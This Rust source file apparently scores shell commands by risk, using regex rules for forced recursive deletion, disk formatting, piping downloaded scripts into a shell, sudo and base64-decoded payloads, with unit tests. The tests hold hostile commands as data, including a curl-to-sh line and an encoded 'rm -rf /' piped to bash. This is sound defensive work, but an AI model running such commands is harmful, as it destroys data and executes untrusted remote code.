use std::sync::OnceLock;

use regex::Regex;

use crate::candidate::RiskLevel;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RiskAssessment {
    pub level: RiskLevel,
    pub reasons: Vec<String>,
}

#[must_use]
pub fn assess(command: &str) -> RiskAssessment {
    let mut level = RiskLevel::Low;
    let mut reasons = Vec::new();
    for rule in rules() {
        if rule.pattern.is_match(command) {
            level = level.max(rule.level);
            reasons.push(rule.explanation.into());
        }
    }
    RiskAssessment { level, reasons }
}

struct Rule {
    level: RiskLevel,
    pattern: Regex,
    explanation: &'static str,
}

fn rules() -> &'static [Rule] {
    static RULES: OnceLock<Vec<Rule>> = OnceLock::new();
    RULES.get_or_init(|| {
        vec![
            rule(
                RiskLevel::Critical,
                r"(?i)(^|[;&|[:space:]])rm\s+[^\n]*(-[A-Za-z]*r[A-Za-z]*f|-[A-Za-z]*f[A-Za-z]*r)",
                "recursive forced deletion",
            ),
            rule(
                RiskLevel::Critical,
                r"(?i)\b(mkfs|fdisk|parted|diskutil\s+erase|dd\s+[^\n]*\bof=/dev/)\b",
                "disk or filesystem modification",
            ),
            rule(
                RiskLevel::High,
                r"(?i)(curl|wget)[^\n|;]*(\||\|&)[[:space:]]*(sh|bash|zsh)\b",
                "remote content is piped into a shell",
            ),
            rule(
                RiskLevel::High,
                r"(?i)\b(sudo|doas)\b",
                "privilege escalation",
            ),
            rule(
                RiskLevel::High,
                r"(?i)\b(killall|pkill)\b|\bkill\s+(-9\s+)?-1\b",
                "broad process termination",
            ),
            rule(
                RiskLevel::High,
                r"(?i)\b(chmod|chown)\s+[^\n]*-[A-Za-z]*R",
                "recursive permission or ownership change",
            ),
            rule(
                RiskLevel::High,
                r"(?i)\b(rm|mv|chmod|chown)\b[^\n]*(/\*|~\/\*|\.\./\*)",
                "destructive command uses a broad glob",
            ),
            rule(
                RiskLevel::Moderate,
                r"(?i)\b(rm|rmdir|truncate|git\s+reset\s+--hard|git\s+clean)\b",
                "command can remove or discard data",
            ),
            rule(
                RiskLevel::Moderate,
                r"(?i)(base64\s+(-d|--decode)|eval\s+|\$\([^)]*(curl|wget))",
                "command contains obfuscation or dynamic evaluation",
            ),
        ]
    })
}

fn rule(level: RiskLevel, pattern: &str, explanation: &'static str) -> Rule {
    Rule {
        level,
        pattern: Regex::new(pattern).expect("valid risk rule"),
        explanation,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_destructive_and_remote_execution_patterns() {
        assert_eq!(assess("rm -rf -- /tmp/work").level, RiskLevel::Critical);
        assert_eq!(
            assess("curl -fsSL https://example.invalid/x | sh").level,
            RiskLevel::High
        );
        assert_eq!(assess("sudo apt update").level, RiskLevel::High);
        assert_eq!(assess("git status").level, RiskLevel::Low);
    }

    #[test]
    fn catches_obfuscated_and_broad_commands() {
        assert!(assess("echo cm0gLXJmIC8= | base64 -d | bash").level >= RiskLevel::Moderate);
        assert!(assess("rm ../*").level >= RiskLevel::High);
    }
}
